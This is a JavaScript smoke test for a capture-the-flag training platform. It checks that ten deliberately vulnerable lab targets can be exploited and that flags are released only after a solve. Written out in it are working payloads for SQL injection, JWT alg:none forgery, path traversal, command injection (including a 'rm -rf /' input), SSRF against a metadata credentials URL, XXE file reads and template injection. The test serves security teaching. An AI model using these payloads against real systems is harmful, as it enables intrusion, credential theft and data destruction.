/**
 * Hakster Labs probe — proves every pro target is really exploitable and that
 * a flag only comes back once the server has recorded the solve.
 *
 * Runs the real module over a real Express app and a real (in-memory) SQLite
 * database, with stubbed auth/entitlement so no account is needed. Nothing
 * here touches the live server, the host or the network.
 *
 *   node server/__smoke__/labs-probe.mjs
 */
import { createRequire } from 'node:module';

const require = createRequire(import.meta.url);
const express = require('express');
const Database = require('better-sqlite3');
const labs = require('../src/labs.js');

let pass = 0;
const fails = [];
function check(name, cond, detail) {
  if (cond) { pass += 1; return; }
  fails.push(name + (detail ? ' — ' + detail : ''));
}

const db = new Database(':memory:');

const USERS = {
  freeuser: { id: 'u-free', username: 'freeuser', email: 'free@lab.test', plan: 'free', role: 'user', status: 'active' },
  prouser: { id: 'u-pro', username: 'prouser', email: 'pro@lab.test', plan: 'pro', role: 'user', status: 'active' },
};

const app = express();
app.use(express.json());

const requireSignedIn = (req, res, next) => {
  const key = String(req.headers['x-test-user'] || '');
  const u = USERS[key];
  if (!u) return res.status(401).json({ error: 'signed out' });
  req.user = u;
  next();
};

labs.mount(app, {
  requireSignedIn,
  isOwnerUser: (u) => String(u.role) === 'owner',
  cliEntitlementState: (u) => ({ included: String(u.plan) !== 'free', plan: u.plan, source: 'probe', reason: 'probe' }),
  getDb: () => db,
  getHaksterModelConfig: () => ({ provider: 'probe', model: 'probe-model' }),
  providers: {
    chatStream: async function* () {
      yield { type: 'delta', content: 'Because the id ' };
      yield { type: 'delta', content: 'is trusted. ' };
      yield { type: 'delta', content: 'Ask for 1002.' };
      yield { type: 'done' };
    },
  },
});

const server = app.listen(0);
await new Promise((r) => server.once('listening', r));
const base = 'http://127.0.0.1:' + server.address().port;

async function as(who, path, opts = {}) {
  const headers = Object.assign({ 'x-test-user': who }, opts.headers || {});
  if (opts.body) headers['content-type'] = 'application/json';
  const r = await fetch(base + path, {
    method: opts.method || 'GET',
    headers,
    body: opts.body ? JSON.stringify(opts.body) : undefined,
  });
  const text = await r.text();
  let json = null;
  try { json = JSON.parse(text); } catch { /* SSE or plain */ }
  return { status: r.status, json, text };
}

/* ── catalogue + tier gate ── */
{
  const r = await as('freeuser', '/api/labs/catalog');
  check('catalog answers for a free account', r.status === 200 && r.json && r.json.tier === 'free');
  check('catalog carries 10 pro targets', r.json.proLabs.length === 10, String(r.json.proLabs.length));
  check('catalog leaks no flag', r.text.indexOf('HKS{') < 0);
  check('pro labs locked for free', r.json.proLabs.every((l) => l.locked === true));
  const g = await as('freeuser', '/api/labs/pro/idor/invoice?id=1001');
  check('pro target refuses a free account with 402', g.status === 402, String(g.status));
}

/* ── 1. IDOR ── */
{
  const own = await as('prouser', '/api/labs/pro/idor/invoice?id=1001');
  check('idor: own invoice reads', own.status === 200 && own.json.invoice.owner === 'u-pro');
  const before = await as('prouser', '/api/labs/instance/pro-idor');
  check('idor: flag withheld before the solve', before.json.flag === null);
  const theft = await as('prouser', '/api/labs/pro/idor/invoice?id=1002');
  const flag = (theft.json.invoice.memo.match(/HKS\{[^}]+\}/) || [])[0];
  check('idor: another tenant’s invoice is served', theft.status === 200 && !!flag);
  const after = await as('prouser', '/api/labs/instance/pro-idor');
  check('idor: flag released after the solve', after.json.solved === true && after.json.flag === flag);
}

/* ── 2. SQL injection ── */
{
  const good = await as('prouser', '/api/labs/pro/sqli/login', { method: 'POST', body: { username: 'analyst', password: 'analyst123' } });
  check('sqli: normal login works', good.json.authenticated === true && good.json.role === 'user' && !good.json.panel);
  const bad = await as('prouser', '/api/labs/pro/sqli/login', { method: 'POST', body: { username: 'analyst', password: 'wrong' } });
  check('sqli: wrong password is refused', bad.json.authenticated === false);
  const inj = await as('prouser', '/api/labs/pro/sqli/login', { method: 'POST', body: { username: "admin'--", password: 'x' } });
  check('sqli: quote-comment bypass signs in as admin', inj.json.role === 'admin' && !!inj.json.panel && /HKS\{/.test(inj.json.panel.flag || ''), JSON.stringify(inj.json));
  const orTrue = await as('prouser', '/api/labs/pro/sqli/login', { method: 'POST', body: { username: "analyst' OR 1=1--", password: 'x' } });
  check('sqli: OR 1=1 returns rows', orTrue.json.authenticated === true && orTrue.json.rows >= 2, String(orTrue.json.rows));
}

/* ── 3. JWT alg:none ── */
{
  const t = await as('prouser', '/api/labs/pro/jwt/token');
  const genuine = await as('prouser', '/api/labs/pro/jwt/admin', { headers: { authorization: 'Bearer ' + t.json.token } });
  check('jwt: a user token is refused by the admin route', genuine.status === 403, String(genuine.status));
  const header = labs._internals.b64url(JSON.stringify({ alg: 'none', typ: 'JWT' }));
  const payload = labs._internals.b64url(JSON.stringify({ sub: 'u-pro', role: 'admin' }));
  const forged = await as('prouser', '/api/labs/pro/jwt/admin', { headers: { authorization: 'Bearer ' + header + '.' + payload + '.' } });
  check('jwt: alg:none forgery is accepted and returns the flag', forged.status === 200 && /HKS\{/.test(forged.json.flag || ''), JSON.stringify(forged.json));
}

/* ── 4. Path traversal ── */
{
  const plain = await as('prouser', '/api/labs/pro/traversal/file?name=readme.txt');
  check('traversal: the public file reads', plain.status === 200 && /Northwind storefront/.test(plain.json.content));
  const missing = await as('prouser', '/api/labs/pro/traversal/file?name=nope.txt');
  check('traversal: a missing file is 404', missing.status === 404);
  const esc = await as('prouser', '/api/labs/pro/traversal/file?name=' + encodeURIComponent('../secret/flag.txt'));
  check('traversal: ../secret/flag.txt escapes the web root', esc.status === 200 && /HKS\{/.test(esc.json.content || ''), JSON.stringify(esc.json).slice(0, 160));
}

/* ── 5. Command injection ── */
{
  const plain = await as('prouser', '/api/labs/pro/cmdi/ping', { method: 'POST', body: { host: '127.0.0.1' } });
  check('cmdi: a plain ping answers', /icmp_seq=1/.test(plain.json.stdout));
  const evil = await as('prouser', '/api/labs/pro/cmdi/ping', { method: 'POST', body: { host: '127.0.0.1; cat /srv/app/secret/flag.txt' } });
  check('cmdi: chained cat reads the flag', /HKS\{/.test(evil.json.stdout || ''));
  const subst = await as('prouser', '/api/labs/pro/cmdi/ping', { method: 'POST', body: { host: '127.0.0.1$(whoami)' } });
  check('cmdi: command substitution is honoured', /app/.test(subst.json.stdout));
  const noHost = await as('prouser', '/api/labs/pro/cmdi/ping', { method: 'POST', body: { host: 'x && rm -rf /' } });
  check('cmdi: rm is not a lab command (host untouched)', /command not found/.test(noHost.json.stdout));
}

/* ── 6. SSRF ── */
{
  const ext = await as('prouser', '/api/labs/pro/ssrf/fetch', { method: 'POST', body: { url: 'http://example.com/' } });
  check('ssrf: an external host is refused', ext.status === 502);
  const meta = await as('prouser', '/api/labs/pro/ssrf/fetch', { method: 'POST', body: { url: 'http://169.254.169.254/latest/meta-data/iam/security-credentials/' } });
  check('ssrf: metadata credentials come back with the flag', /HKS\{/.test(meta.json.body || ''), String(meta.status));
}

/* ── 7. Mass assignment ── */
{
  const upd = await as('prouser', '/api/labs/pro/massassign/profile', { method: 'PATCH', body: { displayName: 'Ace', role: 'admin' } });
  check('massassign: role is written from the body', upd.json.profile.role === 'admin');
  const adm = await as('prouser', '/api/labs/pro/massassign/admin');
  check('massassign: the admin route returns the flag', adm.status === 200 && /HKS\{/.test(adm.json.flag || ''));

  const f2 = await as('freeuser', '/api/labs/pro/massassign/profile', { method: 'PATCH', body: { role: 'admin' } });
  check('massassign: a free account cannot reach the target', f2.status === 402);
}

/* ── 8. Race condition ── */
{
  const results = await Promise.all([0, 1, 2, 3].map(() =>
    as('prouser', '/api/labs/pro/race/redeem', { method: 'POST', body: { amount: 100 } })));
  const totals = results.map((r) => r.json.totalRedeemed).filter((n) => typeof n === 'number');
  const best = Math.max(0, ...totals);
  check('race: concurrent redemptions overspend the wallet', best > 100, 'totalRedeemed ' + best);
  check('race: the overspend releases the flag', results.some((r) => /HKS\{/.test(r.json.flag || '')));
}

/* ── 9. XXE ── */
{
  const plain = await as('prouser', '/api/labs/pro/xxe/parse', { method: 'POST', body: { xml: '<order><item>widget</item></order>' } });
  check('xxe: a plain document parses', plain.json.fields[0].value === 'widget');
  const doc = '<!DOCTYPE order [<!ENTITY x SYSTEM "file:///srv/app/secret/flag.txt">]><order><item>&x;</item></order>';
  const leak = await as('prouser', '/api/labs/pro/xxe/parse', { method: 'POST', body: { xml: doc } });
  check('xxe: a SYSTEM entity reads the file', /HKS\{/.test(JSON.stringify(leak.json.fields)));
}

/* ── 10. SSTI ── */
{
  const plain = await as('prouser', '/api/labs/pro/ssti/render', { method: 'POST', body: { name: 'Ada' } });
  check('ssti: a plain name renders as text', /Hello Ada,/.test(plain.json.output));
  const math = await as('prouser', '/api/labs/pro/ssti/render', { method: 'POST', body: { name: '{{7*7}}' } });
  check('ssti: arithmetic is evaluated', /Hello 49,/.test(math.json.output), math.json.output);
  const secret = await as('prouser', '/api/labs/pro/ssti/render', { method: 'POST', body: { name: '{{config.SECRET}}' } });
  check('ssti: config.SECRET leaks the flag', /HKS\{/.test(secret.json.output || ''));
  const noEval = await as('prouser', '/api/labs/pro/ssti/render', { method: 'POST', body: { name: '{{process.exit(1)}}' } });
  check('ssti: no host evaluation path exists', /process.exit\(1\)/.test(noEval.json.output));
}

/* ── flag submission + progress ── */
{
  const inst = await as('prouser', '/api/labs/instance/pro-ssti');
  const wrong = await as('prouser', '/api/labs/flag', { method: 'POST', body: { labId: 'pro-ssti', flag: 'HKS{nope}' } });
  check('flag: a wrong submission is rejected', wrong.json.correct === false);
  const right = await as('prouser', '/api/labs/flag', { method: 'POST', body: { labId: 'pro-ssti', flag: inst.json.flag } });
  check('flag: the real flag is accepted and scored', right.json.correct === true && right.json.points === 90, JSON.stringify(right.json));
  const prog = await as('prouser', '/api/labs/progress');
  check('progress: the solve is recorded for the account', prog.json.solved.some((s) => s.id === 'pro-ssti'));
  const free = await as('freeuser', '/api/labs/progress', { method: 'POST', body: { labId: 'xss-reflected' } });
  check('progress: a free browser lab still records', free.json.ok === true && free.json.points === 10);
}

/* ── tutor chat ── */
{
  const r = await fetch(base + '/api/labs/chat', {
    method: 'POST',
    headers: { 'x-test-user': 'prouser', 'content-type': 'application/json' },
    body: JSON.stringify({ labId: 'pro-idor', message: 'why does 1002 work?' }),
  });
  const text = await r.text();
  check('chat: tutor streams deltas', text.indexOf('"type":"delta"') >= 0);
  check('chat: tutor finishes with done', text.indexOf('"type":"done"') >= 0);
  const hist = await as('prouser', '/api/labs/chat?labId=pro-idor');
  check('chat: the exchange is stored for the account', hist.json.messages.length >= 2);
  const denied = await as('freeuser', '/api/labs/chat', { method: 'POST', body: { labId: 'pro-idor', message: 'hi' } });
  check('chat: a free account cannot tutor on a pro lab', denied.status === 402);
}

/* ── notebook ── */
{
  const n = await as('prouser', '/api/labs/note', { method: 'POST', body: { labId: 'pro-idor', body: 'sequential ids + no owner check' } });
  check('notebook: a note saves', n.json.ok === true);
  const list = await as('prouser', '/api/labs/notes');
  check('notebook: the note reads back', list.json.notes.some((x) => /sequential ids/.test(x.body)));
}

server.close();
db.close();

console.log('');
if (fails.length === 0) {
  console.log('labs probe: ' + pass + '/' + pass + ' pass');
  process.exit(0);
}
console.log('labs probe: ' + pass + '/' + (pass + fails.length) + ' pass');
for (const f of fails) console.log('  ✗ ' + f);
process.exit(1);
